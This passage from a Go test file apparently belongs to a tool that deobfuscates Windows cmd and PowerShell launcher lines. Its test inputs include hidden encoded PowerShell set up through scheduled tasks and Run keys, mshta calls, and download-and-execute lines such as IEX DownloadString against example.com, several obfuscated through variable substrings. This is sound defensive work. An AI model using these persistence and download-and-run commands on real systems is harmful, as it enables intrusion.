package launch

import (
	"fmt"
	"slices"
	"strings"
	"testing"

	"github.com/xEstiwen/unmask/internal/ps"
)

type openCase struct {
	in            string
	kind          string
	scripts, rest []string
}

func checkOpen(t *testing.T, cases []openCase) {
	t.Helper()
	for _, c := range cases {
		r, ok := Open(c.in, ps.DefaultBudget())
		if !ok || r.Kind != c.kind || !slices.Equal(r.Scripts, c.scripts) || !slices.Equal(r.Rest, c.rest) {
			t.Errorf("Open(%q)\n got %v %q scripts %q rest %q\nwant %q scripts %q rest %q", c.in, ok, r.Kind, r.Scripts, r.Rest, c.kind, c.scripts, c.rest)
		}
	}
}

type list = []string

// What a line holds besides its scripts is in Rest, a command each.
func TestOpenRest(t *testing.T) {
	b := enc("Get-Date")
	checkOpen(t, []openCase{
		{`powershell -c Get-Date`, "ps", list{"Get-Date"}, nil},
		{`cmd /c "schtasks /create /sc onlogon /tn U /tr "powershell -w hidden -enc ` + b + `" /f & powershell -c Start-ScheduledTask U"`, "cmd",
			list{"Start-ScheduledTask U"}, list{`schtasks /create /sc onlogon /tn U /tr "powershell -w hidden -enc ` + b + `" /f`}},
		{`cmd /c "reg add HKCU\Run /d "powershell -enc ` + b + `" /f & powershell -c Get-Host"`, "cmd",
			list{"Get-Host"}, list{`reg add HKCU\Run /d "powershell -enc ` + b + `" /f`}},
		{`cmd /c "echo powershell -enc ` + b + ` > a.bat & powershell -c .\a.bat"`, "cmd",
			list{`.\a.bat`}, list{`echo powershell -enc ` + b + ` > a.bat`}},
		{`cmd /c "if not exist x powershell -enc ` + b + ` & powershell -c Get-Host"`, "cmd",
			list{"-enc " + b, "Get-Host"}, list{`if not exist x`}},
		{`cmd /c "powershell -c Get-Date & mshta ('ht'+'tp://example.com/2')"`, "cmd", list{"Get-Date"}, list{`mshta ('ht'+'tp://example.com/2')`}},
		{`cmd /c "set u=('ht'+'tp://example.com/3')& powershell -c Get-Date"`, "cmd", list{"Get-Date"}, list{`set u=('ht'+'tp://example.com/3')`}},
		{`cmd /c "powershell -c Get-Date & rem x & powershell -enc ` + b + `"`, "cmd", list{"Get-Date"}, list{`rem x & powershell -enc ` + b}},
		{`cmd /c "powershell -File a.ps1 -Data ('a'+'b') & powershell -c Get-Date"`, "cmd", list{"Get-Date"}, list{`powershell -File a.ps1 -Data ('a'+'b')`}},
		{`cmd /c "cmd /c (cd ^x^& dir) & powershell -c Get-Date"`, "cmd", list{"Get-Date"}, list{`cd x`, `dir`}},
		{`cmd /c "wmic process call create "calc ('a'+'b')" & powershell -c Get-Date"`, "cmd", list{"Get-Date"}, list{`wmic process call create "calc ('a'+'b')"`}},
		{`wmic process call create "powershell -c Get-Date", "C:\a"`, "wmic", list{"Get-Date"}, list{`"C:\a"`}},
		{`powershell -enc ` + b + ` -x ('a'+'b')`, "ps", list{"-enc " + b}, list{`-x ('a'+'b')`}},
		// What a script carries is not told twice.
		{`cmd /c "set x=Get-Date&& set y=1&& powershell iex $env:x"`, "var", list{"Get-Date"}, list{`set y=1`}},
		{`cmd /c "set x=http://example.com/&& powershell -c iwr $env:x"`, "cmd", list{`iwr $env:x`}, list{`set x=http://example.com/`}},
		{`cmd /c "set x=Get-Date&& call powershell -c %x%"`, "cmd", list{"Get-Date"}, nil},
		{`cmd /c "echo Get-Date | powershell -"`, "stdin", list{"Get-Date"}, nil},
		{`cmd /c "echo a | powershell -c Get-Date"`, "cmd", list{"Get-Date"}, list{"echo a"}},
		{`cmd /c "echo Get-Date | findstr a | powershell -c Get-Host"`, "cmd", list{"Get-Host"}, list{"echo Get-Date", "findstr a"}},
	})
}

// Two processes share no variables: their scripts are not one text.
func TestOpenSeparateProcesses(t *testing.T) {
	a, b := enc("Get-Date"), enc("Get-Host")
	checkOpen(t, []openCase{
		{`cmd /c "powershell -c $x='Write-Host a' & powershell -c iex $x"`, "cmd", list{`$x='Write-Host a'`, `iex $x`}, nil},
		{`cmd /c "powershell -enc ` + a + ` & powershell -enc ` + b + `"`, "cmd", list{"-enc " + a, "-enc " + b}, nil},
		{`cmd /c "powershell -c 'a' & (powershell -enc ` + b + `)"`, "cmd", list{"'a'", "-enc " + b}, nil},
	})
}

// Code that runs a variable or its input may do more than that.
func TestOpenOtherStatements(t *testing.T) {
	checkOpen(t, []openCase{
		{`cmd /c "set x=Write-Host a&& powershell iex $env:x; iwr ('ht'+'tp://example.com/2')"`, "var",
			list{`Write-Host a`}, list{`iex $env:x; iwr ('ht'+'tp://example.com/2')`}},
		{`cmd /c "set x=Write-Host a&& powershell iwr http://example.com/z -o z.exe; iex $env:x"`, "cmd",
			list{`iwr http://example.com/z -o z.exe; iex $env:x`}, list{`set x=Write-Host a`}}, // what iwr does to $env:x is not known
		{`cmd /c "echo Write-Host a | powershell -c iex $input; Start-Process ('c'+'alc')"`, "stdin",
			list{`Write-Host a`}, list{`iex $input; Start-Process ('c'+'alc')`}},
		{`cmd /c "set x=Write-Host a&& powershell iex $env:x"`, "var", list{`Write-Host a`}, nil},
		{`cmd /c "echo Write-Host a | powershell -c iex $input"`, "stdin", list{`Write-Host a`}, nil},
	})
}

// The value of a variable is known only where the line leaves no doubt.
func TestOpenUnknownValues(t *testing.T) {
	for _, c := range []struct {
		in   string
		rest list
	}{
		{`cmd /v:on /c "set y=Write-Host a&& for %i in (1 2) do set y=!y!b&& powershell iex $env:y"`,
			list{`set y=Write-Host a`, `for %i in (1 2) do`, `set y=!y!b`}},
		{`cmd /v:on /c "set r=x&& set s=ih tsoH&& for /L %i in (9,-1,0) do set r=!r!!s:~%i,1!&& powershell iex $env:y"`,
			list{`set r=x`, `set s=ih tsoH`, `for /L %i in (9,-1,0) do`, `set r=!r!!s:~%i,1!`}},
		{`cmd /c "set y=Write-Host a&& if 1==1 set y=Write-Host b&& powershell iex $env:y"`,
			list{`set y=Write-Host a`, `if 1==1`, `set y=Write-Host b`}},
		{`cmd /c "set y=Write-Host a&& if exist c:\x (set y=Write-Host b) & powershell iex $env:y"`,
			list{`set y=Write-Host a`, `if exist c:\x`, `set y=Write-Host b`}},
		{`cmd /c "set y=a&(if not defined z (echo 1& echo 2) else set y=b) & powershell iex $env:y"`,
			list{`set y=a`, `if not defined z`, `echo 1`, `echo 2`, `set y=b`}},
		{`cmd /c "(if /i a == b (echo 1) & set y=b) & powershell iex $env:y"`, list{`if /i a == b`, `echo 1`, `set y=b`}},
		{`cmd /c "set y=a& for /f "tokens=*" %i in ('whoami ^| more') do set y=%i& powershell iex $env:y"`,
			list{`set y=a`, `for /f "tokens=*" %i in ('whoami | more') do`, `set y=%i`}},
		{`cmd /c "for %i in (a b) do set y=%i& powershell iex $env:y"`, list{`for %i in (a b) do`, `set y=%i`}},
		{`cmd /c "set y=a& for %i in (1 2) do (powershell iex $env:y& set y=b)"`, list{`set y=a`, `for %i in (1 2) do`, `set y=b`}},
		// What s runs the second time sets y.
		{`cmd /v /c "set y=a& set s=echo& for %i in (1 2) do (powershell iex $env:y& !s! z& set s=set y=b)"`,
			list{`set y=a`, `set s=echo`, `for %i in (1 2) do`, `!s! z`, `set s=set y=b`}},
		{`cmd /c "set y=a& call :sub & powershell iex $env:y"`, list{`set y=a`, `call :sub`}},
		{`cmd /c "set y=a& call x & powershell iex $env:y"`, list{`set y=a`, `call x`}},
		{`cmd /c "set y=a& "c:\x y\z.BAT" 1 & powershell iex $env:y"`, list{`set y=a`, `"c:\x y\z.BAT" 1`}},
		{`cmd /c "set y=a& %q% y=b & powershell iex $env:y"`, list{`set y=a`, `%q% y=b`}},
		{`cmd /c "set y=a& set %q%=b & powershell iex $env:y"`, list{`set y=a`, `set %q%=b`}},
		{`cmd /c "setlocal & set y=a& endlocal & powershell iex $env:y"`, list{`setlocal`, `set y=a`, `endlocal`}},
		{`cmd /c "set y=1& set /a "z=2, y+=1" & powershell iex $env:y"`, list{`set y=1`, `set /a "z=2, y+=1"`}},
		{`cmd /c "set path=a& path b& powershell iex $env:path"`, list{`set path=a`, `path b`}},
		{`cmd /c "set y=a& (set y=b)|more& powershell iex $env:y"`, list{`set y=a`, `set y=b`, `more`}},
		{`cmd /c "set y=a& start /b set y=b& powershell iex $env:z"`, list{`set y=a`, `start /b set y=b`}},
		// The command in front decides whether it is set.
		{`cmd /c "set y=a|| set y=b& powershell iex $env:y"`, list{`set y=a`, `set y=b`}},
		{`cmd /c "set y=a& foo && set y=b & powershell iex $env:y"`, list{`set y=a`, `foo`, `set y=b`}},
		{"cmd /c \"set /\xffy=1& powershell iex $env:y\"", list{"set /\xffy=1"}},
		// Something is left to fill in.
		{`cmd /c "set y=abc%os%Write-Host hi&& powershell iex $env:y.Substring(7)"`, list{`set y=abc%os%Write-Host hi`}},
		{`cmd /v /c "set y=abc!os!Write-Host hi&& powershell iex $env:y.Substring(7)"`, list{`set y=abc!os!Write-Host hi`}},
		{`cmd /c "set y=%~dp0a&& powershell iex $env:y"`, list{`set y=%~dp0a`}},
		{`cmd /c "echo abc%os%Write-Host hi| powershell iex $input.Substring(7)"`, list{`echo abc%os%Write-Host hi`}},
	} {
		r, ok := Open(c.in, ps.DefaultBudget())
		if !ok || r.Kind != "cmd" || len(r.Scripts) != 1 || !strings.HasPrefix(r.Scripts[0], "iex $") || !slices.Equal(r.Rest, c.rest) {
			t.Errorf("Open(%q)\n got %q %q rest %q\nwant rest %q", c.in, r.Kind, r.Scripts, r.Rest, c.rest)
		}
	}
}

// What cmd makes of a variable that the line sets.
func TestOpenExpansion(t *testing.T) {
	for _, c := range []struct{ value, ref, want string }{
		{`Wr@te-Host hi`, `x:@=i`, `Write-Host hi`},
		{`aXbxc`, `X:x=--`, `a--b--c`},
		{`aXbxc`, `x:x=`, `abc`},
		{`abcabc`, `x:*B=z`, `zcabc`},
		{`abcabc`, `x:*q=z`, `abcabc`},
		{`abcabc`, `x:q=z`, `abcabc`},
		{`abc`, `x:b=d=e`, `ad=ec`},
		{`abcdef`, `x:~2`, `cdef`},
		{`abcdef`, `x:~1,3`, `bcd`},
		{`abcdef`, `x:~-3,2`, `de`},
		{`abcdef`, `x:~1,-2`, `bcd`},
		{`abcdef`, `x:~-99,1`, `a`},
		{`abcdef`, `x:~4,99`, `ef`},
		{`abcdef`, `x:~0x1, 2`, `bc`},
		{`äöüa`, `x:~1,2`, `öü`},
		// Not read: the text stays.
		{`abc`, `x:~a`, ``}, {`abc`, `x:=a`, ``}, {`abc`, `x:b`, ``}, {`abc`, `x:`, ``},
	} {
		want := c.want
		if want == "" {
			want = "%" + c.ref + "%"
		}
		in := `cmd /c "set x=` + c.value + `&& call powershell -c '%` + c.ref + `%'"`
		if r, _ := Open(in, ps.DefaultBudget()); !slices.Equal(r.Scripts, list{"'" + want + "'"}) {
			t.Errorf("Open(%q) = %q, want '%s'", in, r.Scripts, want)
		}
	}
	checkOpen(t, []openCase{
		{`cmd /c "set x=Wr@te-Host hi&& call set y=%x:@=i%&& powershell iex $env:y"`, "var", list{`Write-Host hi`}, list{`set x=Wr@te-Host hi`}},
		{`cmd /c "set x=Wr@te-Host hi&& call set x=%x:@=i%&& powershell iex $env:x"`, "var", list{`Write-Host hi`}, list{`set x=Wr@te-Host hi`}},
		{`cmd /v /c "set x=Wr@te-Host hi&& set y=!x:@=i!&& powershell iex $env:y"`, "var", list{`Write-Host hi`}, list{`set x=Wr@te-Host hi`}},
		{`cmd /v /c "set x=Wr@te-Host hi&& echo !x:@=i! | powershell -"`, "stdin", list{`Write-Host hi`}, list{`set x=Wr@te-Host hi`}},
		{`cmd /c "set x=po@wershell -c Get-Date&& call %x:@=%"`, "cmd", list{`Get-Date`}, list{`set x=po@wershell -c Get-Date`}},
		{`cmd /c "foo && set y=Get-Date && powershell iex $env:y"`, "var", list{`Get-Date`}, list{`foo`}},
		{`cmd /c "set x=Get-&& call set y=%x%Date & powershell iex $env:y"`, "var", list{`Get-Date`}, nil},
		// A % that is no variable is PowerShell's.
		{`cmd /c "set x=1,2^|%{$_}^|%{$_}&& powershell iex $env:x"`, "var", list{`1,2|%{$_}|%{$_}`}, nil},
		// if and for do not hide what they run.
		{`cmd /c "if not exist C:\x powershell -c Get-Date"`, "cmd", list{`Get-Date`}, list{`if not exist C:\x`}},
		{`cmd /c "if "a b"=="a b" (powershell -c Get-Date) else powershell -c Get-Host"`, "cmd", list{`Get-Date`, `Get-Host`}, list{`if "a b"=="a b"`}},
		{`cmd /c "for /l %i in (1,1,3) do @powershell -c Get-Date"`, "cmd", list{`Get-Date`}, list{`for /l %i in (1,1,3) do`}},
		{`cmd /c "(if a==b (echo 1) >x 2>&1 else echo 2) >>y & powershell -c Get-Date"`, "cmd", list{`Get-Date`},
			list{`if a==b`, `echo 1`, `>x 2>&1`, `echo 2`, `>>y`}},
		// A value the loop does not touch is known in it.
		{`cmd /c "set x=Get-Date&& for %i in (1 2) do powershell iex $env:x"`, "var", list{`Get-Date`}, list{`for %i in (1 2) do`}},
		{`cmd /c "for %i in (1 2) do set x=Get-Date& powershell iex $env:x"`, "var", list{`Get-Date`}, list{`for %i in (1 2) do`}},
		// A for that is not read ends the line.
		{`cmd /c "powershell -c Get-Date & for %i in 1 do powershell -c Get-Host & set x=1"`, "cmd", list{`Get-Date`}, list{`for %i in 1 do powershell -c Get-Host & set x=1`}},
	})
	checkNot(t, `cmd /c "for %i in 1 do powershell & powershell -c Get-Date & set x=1"`)
}

// The caller's budget bounds the folding, and is told what it took.
func TestOpenBudget(t *testing.T) {
	const in = `cmd /c "set x=Get-Date&& powershell iex $env:x"`
	r, ok := Open(in, ps.DefaultBudget())
	if !ok || r.Kind != "var" || r.Steps <= 0 || r.Steps > ps.DefaultBudget().Steps {
		t.Errorf("Open: %+v %v", r, ok)
	}
	// Without steps the line is still read.
	b := ps.DefaultBudget()
	b.Steps = 0
	r, ok = Open(in, b)
	if !ok || r.Kind != "cmd" || !slices.Equal(r.Scripts, list{`iex $env:x`}) || !slices.Equal(r.Rest, list{`set x=Get-Date`}) || r.Steps != 0 {
		t.Errorf("Open without steps: %+v %v", r, ok)
	}
	many := `cmd /c set x=Get-Date` + strings.Repeat(`&powershell -c $i=1..99999^|%{$_*2};iex $env:x`, 1000)
	for _, steps := range []int{1, 100, 20_000, 200_000} {
		b.Steps = steps
		if r, ok := Open(many, b); !ok || r.Steps > steps || r.Steps < min(steps, 20_000) {
			t.Errorf("Open with %d steps took %d, %v", steps, r.Steps, ok)
		}
	}
	// Running out of steps does not make a constant depend on a variable.
	for b.Steps = 0; b.Steps < 10_000; b.Steps += 9 {
		if r, ok := Open(`cmd /c "set x=1&& powershell -c iex ('Get'+'-Date')"`, b); !ok || r.Kind != "cmd" {
			t.Fatalf("Open with %d steps: %+v", b.Steps, r)
		}
	}
	if r, _ := Open(`powershell -c Get-Date`, ps.DefaultBudget()); r.Steps != 0 {
		t.Errorf("nothing was folded, but %d steps taken", r.Steps)
	}
	// The steps count also when the line turns out not to be a launcher.
	if r, ok := Open(`cmd /v /c "set x='`+strings.Repeat("a", 100)+`'&& powershell iex $env:x !x!!x!!x!"`, ps.DefaultBudget()); ok || r.Steps <= 0 {
		t.Errorf("Open: %+v %v", r, ok)
	}
}

// A line typed at a prompt or taken from a batch file is read as cmd does it
// when it shows cmd's syntax.
func TestOpenBatchLine(t *testing.T) {
	b, c := enc("Get-Date"), enc("Get-Host")
	checkOpen(t, []openCase{
		{`powershell -c iwr http://example.com/a ^| iex`, "ps", list{`iwr http://example.com/a | iex`}, nil},
		{`powershell -c "$a='Write-'+'Host hi'" ^; ie^x $a`, "ps", list{`$a='Write-'+'Host hi' ; iex $a`}, nil},
		{`powershell -c "iex ('Write-'+'Host hi')" & exit`, "ps", list{`iex ('Write-'+'Host hi')`}, list{`exit`}},
		{`powershell -c "iex ('Write-'+'Host hi')"&& exit`, "ps", list{`iex ('Write-'+'Host hi')`}, list{`exit`}},
		{`powershell -enc ` + b + ` & powershell -enc ` + c, "ps", list{"-enc " + b, "-enc " + c}, nil},
		{`powershell -c $x='Write-Host a' & powershell -c iex $x`, "ps", list{`$x='Write-Host a'`, `iex $x`}, nil},
		{`ping -n 5 192.0.2.1 >nul & powershell -enc ` + b, "ps", list{"-enc " + b}, list{`ping -n 5 192.0.2.1 >nul`}},
		{`wmic process call create "powershell -c Get-Date" & exit`, "wmic", list{`Get-Date`}, list{`exit`}},
	})
	// All of this is PowerShell's.
	for _, code := range []string{
		`& {Get-Date}`, `&{Get-Date}`, `$a=1; & {$a}`, `$a | & {$input}`, `(& {1})`, `$a=& {1}`, `{1} | % {& $_}`, `& 'C:\a b.exe' 1`,
		`'a & b'`, `'a ^| b' -match '^(a)'`, `git show HEAD^`, `iwr http://example.com/?a=1&b=2`, `Get-Date 2>&1`, `Get-Date | Out-Host`,
		`Get-Date; & cmd /c dir`, `'a' -replace '^a','b' & 'c'`,
	} {
		checkOpen(t, []openCase{{`powershell -c ` + code, "ps", list{code}, nil}})
	}
	checkOpen(t, []openCase{
		{`powershell -c "gci & exit"`, "ps", list{`gci & exit`}, nil},
		{`powershell -c "a \"b & exit\" c"`, "ps", list{`a "b & exit" c`}, nil},
		{`powershell -c "gc a.txt" | iex`, "ps", list{`gc a.txt | iex`}, nil},
	})
}

// The commands of cmd need no cmd /c in front.
func TestOpenBareCommands(t *testing.T) {
	b := enc("Get-Date")
	checkOpen(t, []openCase{
		{`start /b powershell -w hidden -c "Get-Date"`, "ps", list{`Get-Date`}, nil},
		{`echo Get-Date | powershell -`, "stdin", list{`Get-Date`}, nil},
		{`set x=Get-Date&& powershell iex $env:x`, "var", list{`Get-Date`}, nil},
		{`@echo off & powershell -enc ` + b, "ps", list{"-enc " + b}, list{`echo off`}},
		{`@powershell -c Get-Date`, "ps", list{`Get-Date`}, nil},
		{`call cmd /c powershell -c Get-Date`, "cmd", list{`Get-Date`}, nil},
		{`if exist a.txt powershell -c Get-Date`, "ps", list{`Get-Date`}, list{`if exist a.txt`}},
		// rundll32 takes the arguments of cmd as one.
		{`rundll32 shell32.dll,ShellExec_RunDLL "cmd.exe" "/c powershell -enc ` + b + `"`, "rundll", list{"-enc " + b}, nil},
		{`rundll32 shell32.dll,ShellExec_RunDLL "cmd" "/c powershell -c Write-Host ('a'+'b')"`, "rundll", list{`Write-Host ('a'+'b')`}, nil},
	})
	checkNot(t, `start powershell -ArgumentList '-enc `+b+`'`, `Start PowerShell and run Get-Date`, `echo powershell -c Get-Date`,
		`set x=powershell -c Get-Date`, `set x 1; powershell -c Get-Date`, `if ($x) { powershell -c Get-Date }`, `for ($i=0;;) {powershell -c a}`,
		`echo hello | powershell is a common pattern`, `@{a='powershell -c Get-Date'}`, `@('a') | powershell -c Get-Date`,
		`Call powershell from cmd`, `echo 'a' > b; powershell -c Get-Date`)
}

// cmd fills in %x% when it reads a line, before any set on that line has run.
func TestOpenWhenExpanded(t *testing.T) {
	const get = `set a=Get-Date`
	checkOpen(t, []openCase{
		{`cmd /c "set a=Get-Date&& powershell -c %a%"`, "cmd", list{`%a%`}, list{get}},
		{`set a=Get-Date& powershell -c %a%`, "ps", list{`%a%`}, list{get}},
		{`cmd /c "set a=Get-Date&& powershell -c %a:~0,3%"`, "cmd", list{`%a:~0,3%`}, list{get}},
		{`cmd /c "set a=Get-Date&& start /b powershell -c %a%"`, "cmd", list{`%a%`}, list{get}},
		{`cmd /c "set a=Get-Date&& set b=%a%&& powershell iex $env:b"`, "cmd", list{`iex $env:b`}, list{get, `set b=%a%`}},
		{`cmd /c "set a=Get-Date&& if 1==1 powershell -c %a%"`, "cmd", list{`%a%`}, list{get, `if 1==1`}},
		// call reads its command once more, and so does another cmd.
		{`cmd /c "set a=Get-Date&& call powershell -c %a%"`, "cmd", list{`Get-Date`}, nil},
		{`cmd /c "set a=Get-Date&& @c^all  powershell -c %a%"`, "cmd", list{`Get-Date`}, nil},
		{`cmd /c "set a=Get-Date&& start /b call powershell -c %a%"`, "cmd", list{`Get-Date`}, nil},
		{`cmd /c "set a=Get-Date&& cmd /c powershell -c %a%"`, "cmd", list{`Get-Date`}, nil},
		{`cmd /c "set a=Get-Date&& start cmd /c powershell -c %a%"`, "cmd", list{`Get-Date`}, nil},
		{`cmd /v /c "set a=Get-Date&& powershell -c !a!"`, "cmd", list{`Get-Date`}, nil},
		{`cmd /v /c "set a=Get-Date&& powershell -c %a%"`, "cmd", list{`%a%`}, list{get}},
		// The other cmd takes the value from before its own line, call too.
		{`cmd /c "set a=Get-Date&& cmd /c (set a=Get-Host^& powershell -c %a%)"`, "cmd", list{`Get-Date`}, list{`set a=Get-Host`}},
		{`cmd /c "set a=Get-Date&& cmd /c (set a=Get-Host^& call powershell -c %a%)"`, "cmd", list{`Get-Date`}, list{`set a=Get-Host`}},
		{`cmd /c "set a=Get-Date&& set /p a=x&& cmd /c (set a=Get-Host^& call powershell -c %a%)"`, "cmd", list{`%a%`}, list{get, `set /p a=x`, `set a=Get-Host`}},
		// Each line that is piped into cmd is read when the ones before have run.
		{`cmd /c "(echo set a=Get-Date& echo powershell -c %a%) | cmd"`, "cmd", list{`Get-Date`}, nil},
		{`cmd /c "(echo set a=Get-Date^& powershell -c %a%) | cmd"`, "cmd", list{`%a%`}, list{get}},
		// In a pipe cmd starts another one for its own commands.
		{`cmd /c "set a=Get-Date&& echo %a% | powershell -"`, "stdin", list{`Get-Date`}, nil},
		{`cmd /c "set a=Get-Date&& echo a | powershell -c %a%"`, "cmd", list{`%a%`}, list{get, `echo a`}},
	})
}

// What is left to fill in counts, whatever the name looks like.
func TestOpenLeftUnread(t *testing.T) {
	for _, set := range []string{
		`set y=a%1x%b`, `set y=a%_%b`, `set y=a%ä%b`, `set y=a%x:~1%b`, `set y=a%x-y:b=c%b`, `set y=a^%x^%b`, `set y=a%~nx1b`, `set y=a%x+y%`,
		`set y=a%[x]%b`,
	} {
		in := `cmd /c "` + set + `&& powershell iex $env:y"`
		if r, _ := Open(in, ps.DefaultBudget()); r.Kind != "cmd" || !slices.Equal(r.Scripts, list{`iex $env:y`}) {
			t.Errorf("Open(%q) = %q %q", in, r.Kind, r.Scripts)
		}
	}
	checkOpen(t, []openCase{
		{`cmd /c "echo a%1x%b| powershell iex $input"`, "cmd", list{`iex $input`}, list{`echo a%1x%b`}},
		{`cmd /c "set y=a& set %1x%=b & powershell iex $env:y"`, "cmd", list{`iex $env:y`}, list{`set y=a`, `set %1x%=b`}},
		{`cmd /c "set y=a& %1x% y=b & powershell iex $env:y"`, "cmd", list{`iex $env:y`}, list{`set y=a`, `%1x% y=b`}},
		// Beside the name of a program it does not matter.
		{`cmd /c "set y=a& foo %1x% & powershell iex $env:y"`, "var", list{`a`}, list{`foo %1x%`}},
		{`cmd /c "set y=1..3^|%{$_*2}^|%{$_}&& powershell iex $env:y"`, "var", list{`1..3|%{$_*2}|%{$_}`}, nil},
		{`cmd /c "set y=gps^|% Name^|% Length&& powershell iex $env:y"`, "var", list{`gps|% Name|% Length`}, nil},
		{`cmd /v /c "set x='a!b'&& set y=%x%&& cmd /c powershell iex $env:y"`, "cmd", list{`iex $env:y`}, list{`set x='a!b'`, `set y=%x%`}},
	})
}

// A chain of replacements reads the whole value each time.
func TestOpenManyReplacements(t *testing.T) {
	var in strings.Builder
	in.WriteString(`cmd /c "set x=`)
	in.WriteString(strings.Repeat(`Write-Host 1234567890;`, 20))
	in.WriteString(`&& `)
	for i := range 10 {
		fmt.Fprintf(&in, `call set x=%%x:%d=%c%%&& `, i, 'a'+i)
	}
	in.WriteString(`powershell iex $env:x"`)
	if r, _ := Open(in.String(), ps.DefaultBudget()); !slices.Equal(r.Scripts, list{strings.Repeat(`Write-Host bcdefghija;`, 20)}) {
		t.Errorf("got %q", r.Scripts)
	}
}

// cmd puts a value in where it is asked for although it holds a variable that
// the line does not set: only what $env:x reads depends on that one.
func TestOpenVagueValues(t *testing.T) {
	checkOpen(t, []openCase{
		{`cmd /c "set p=%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe&& call %p% -w hidden -c IEX ('Write-'+'Host i1')"`, "cmd",
			list{`IEX ('Write-'+'Host i1')`}, nil},
		{`cmd /c "set x=(New-Object Net.WebClient).DownloadFile('http://exa'+'mple.com/i2','%TEMP%\a.exe');Start '%TEMP%\a.exe'&& call powershell -w hidden %x%"`, "cmd",
			list{`(New-Object Net.WebClient).DownloadFile('http://exa'+'mple.com/i2','%TEMP%\a.exe');Start '%TEMP%\a.exe'`}, nil},
		{`cmd /c "set f=%TEMP%\a.ps1&& call powershell -c iwr http://example.com/i6 -o %f%; . %f%"`, "cmd",
			list{`iwr http://example.com/i6 -o %TEMP%\a.ps1; . %TEMP%\a.ps1`}, nil},
		{`cmd /v:on /c "set f=!TEMP!\a.ps1&& powershell -c iwr http://example.com/i8 -o !f!"`, "cmd",
			list{`iwr http://example.com/i8 -o !TEMP!\a.ps1`}, nil},
		{`cmd /c "set f=%TEMP%\a&& call set g=%f%.ps1&& call powershell -c . %g%"`, "cmd", list{`. %TEMP%\a.ps1`}, nil},
		// Where the characters are is not known, nor what $env:x holds.
		{`cmd /c "set f=%TEMP%\abc&& call powershell -c '%f:~0,3%' '%f:a=b%'"`, "cmd", list{`'%f:~0,3%' '%f:a=b%'`}, list{`set f=%TEMP%\abc`}},
		{`cmd /c "set f=%TEMP%\abc&& powershell iex $env:f"`, "cmd", list{`iex $env:f`}, list{`set f=%TEMP%\abc`}},
		{`cmd /c "set f=%TEMP%\abc&& call set g=%f%d&& powershell iex $env:g"`, "cmd", list{`iex $env:g`}, list{`call set g=%TEMP%\abcd`}},
	})
}

const alphabet = `abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789 -./:;()'$+_,`

// spelled is text as references to single characters of the variable a.
func spelled(text, mark string) string {
	var b strings.Builder
	for _, c := range text {
		fmt.Fprintf(&b, "%sa:~%d,1%s", mark, strings.IndexRune(alphabet, c), mark)
	}
	return b.String()
}

// Scripts picked from an alphabet, a character at a time.
func TestOpenAlphabet(t *testing.T) {
	const pay = `IEX (New-Object Net.WebClient).DownloadString('http://example.com/dos')`
	for _, n := range []int{1, 5, 28} {
		text := strings.Repeat(pay+";", n)[:n*len(pay)]
		for _, a := range []string{alphabet, alphabet + `{}[]~#@?=*`, alphabet + `äöü`} {
			set := `set a=` + a + `&& `
			checkOpen(t, []openCase{
				{`cmd /c "` + set + `call ` + spelled(`powershell -c `+text, "%") + `"`, "cmd", list{text}, list{`set a=` + a}},
				{`cmd /c "` + set + `call powershell -c ` + spelled(text, "%") + `"`, "cmd", list{text}, list{`set a=` + a}},
				{`cmd /v /c "` + set + `powershell -c ` + spelled(text, "!") + `"`, "cmd", list{text}, list{`set a=` + a}},
				{`cmd /c "` + set + `call set b=` + spelled(text, "%") + `&& powershell iex $env:b"`, "var", list{text}, list{`set a=` + a}},
			})
		}
	}
}

// Where a line asks for more text than there may be, what came before counts.
func TestOpenKeepsWhatItRead(t *testing.T) {
	b := enc("Get-Date")
	grow := strings.Repeat(`call set x=%x%%x%& `, 20) + `rem`
	for _, c := range []struct{ in, rest string }{
		{`cmd /c "powershell -enc ` + b + `& set x=iex 'aaaaaaaaaaaaaaaaaaaaaaaa'& ` + grow + `& schtasks /tr "powershell -enc ` + b + `""`, `schtasks /tr "powershell -enc ` + b + `"`},
		{`cmd /c "powershell -enc ` + b + `& set x=iex 'aaaaaaaaaaaaaaaaaaaaaaaa'& (` + grow + `)& cmd /c foo & mshta b"`, `mshta b`},
		{`cmd /c "powershell -enc ` + b + `& cmd /c (set x=iex 'aaaaaaaaaaaaaaaaaaaaaaaa'^& ` + strings.ReplaceAll(grow, "&", "^&") + `)& mshta b"`, `mshta b`},
		{`cmd /c "powershell -enc ` + b + `& ` + strings.Repeat("(", 20) + ` mshta b"`, `mshta b`},
	} {
		r, ok := Open(c.in, ps.DefaultBudget())
		rest := strings.Join(r.Rest, "\n")
		if !ok || !slices.Equal(r.Scripts, list{"-enc " + b}) || !strings.Contains(rest, c.rest) {
			t.Errorf("Open(%q)\n got %v %q rest %.900q", c.in, ok, r.Scripts, rest)
		}
		// The payload that a variable could no longer be filled in with.
		if strings.Contains(c.in, "'aaaa") && !strings.Contains(rest, "'aaaaaaaaaaaaaaaaaaaaaaaa'") {
			t.Errorf("Open(%q) lost the value of x: %.900q", c.in, rest)
		}
	}
}

// Commands like cd set no variable, and what follows them behind && runs.
func TestOpenHarmlessCommands(t *testing.T) {
	const set, run = `set x=iex 'Get-Date'`, `powershell iex $env:x`
	for _, first := range []string{
		`cd %TEMP%`, `cd /d %TEMP%`, `cd..`, `cd\`, `chdir %TEMP%`, `pushd %TEMP%`, `echo on>%TEMP%\a`, `title %foo%`,
		`mode con: cols=15 lines=1`, `mode.com 15,1`, `color 0a`, `cls`, `@cls`, `CLS`, `call cd %TEMP%`, `call cls`, `chcp 65001`, `chcp 65001>nul`,
	} {
		for _, line := range []string{
			first + `&& ` + set + `& ` + run, first + `& ` + set + `&& ` + run, set + `& ` + first + `& ` + run,
			set + `&& ` + first + `&& ` + run, first + `&& ` + first + `&& ` + set + `& ` + run,
		} {
			r, ok := Open(`cmd /c "`+line+`"`, ps.DefaultBudget())
			if !ok || r.Kind != "var" || !slices.Equal(r.Scripts, list{`iex 'Get-Date'`}) {
				t.Errorf("Open(%q): %v %q rest %q", line, ok, r.Scripts, r.Rest)
			}
		}
	}
	if r, ok := Open(`cmd /c "`+set+`& `+run+`& rem a & `+run+`"`, ps.DefaultBudget()); !ok || r.Kind != "var" {
		t.Errorf("rem: %+v %v", r, ok)
	}
	// Here x may not be set, or be another one.
	for _, line := range []string{
		`foo&& ` + set + `& ` + run, `cd %TEMP%|| ` + set + `& ` + run, `cd %TEMP%&& foo&& ` + set + `& ` + run, `foo&& cd %TEMP%&& ` + set + `& ` + run,
